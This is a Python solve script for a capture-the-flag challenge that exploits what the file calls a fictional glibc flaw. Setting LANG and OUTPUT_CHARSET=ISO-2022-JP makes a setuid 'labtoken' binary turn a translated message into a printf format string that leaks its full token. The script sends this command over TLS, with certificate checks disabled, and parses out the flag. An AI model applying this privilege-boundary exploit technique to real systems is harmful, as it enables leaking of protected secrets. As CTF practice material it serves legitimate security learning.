#!/usr/bin/env python3
"""NDayResearcher solve.

glibc n-day (fictional CVE-2026-136270): OUTPUT_CHARSET is honoured in
secure-execution mode, so the setuid labtoken converts translated messages
to an attacker-chosen charset.  With LANG=ja_JP.UTF-8 and
OUTPUT_CHARSET=ISO-2022-JP the Japanese catalog message becomes a printf
format string whose JIS byte pairs include 0x25 0x73 ('%s'), making printf
print its token argument (the flag) in full instead of the first 8 chars.
"""
import re, socket, ssl, sys

HOST = "javjwfhz3ctcmyns1k47ut-pwn-ndayresearcher.instances.bsides.shellmates.club"
PORT = 443
CMD = "LANG=ja_JP.UTF-8 OUTPUT_CHARSET=ISO-2022-JP /usr/local/bin/labtoken status\n"

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

raw = socket.create_connection((HOST, PORT), timeout=15)
s = ctx.wrap_socket(raw, server_hostname=HOST)  # SNI is required by the gateway
s.settimeout(8)

data = b""
try:
    while b"$ " not in data:
        c = s.recv(4096)
        if not c:
            break
        data += c
except socket.timeout:
    pass

s.sendall(CMD.encode())
out = b""
try:
    while b"}" not in out:
        c = s.recv(4096)
        if not c:
            break
        out += c
except socket.timeout:
    pass

text = out.decode(errors="replace")
print(text)
m = re.search(r"shellmates\{[ -~]*?\}", text)
if m:
    print("FLAG:", m.group(0))
else:
    sys.exit("flag not found")
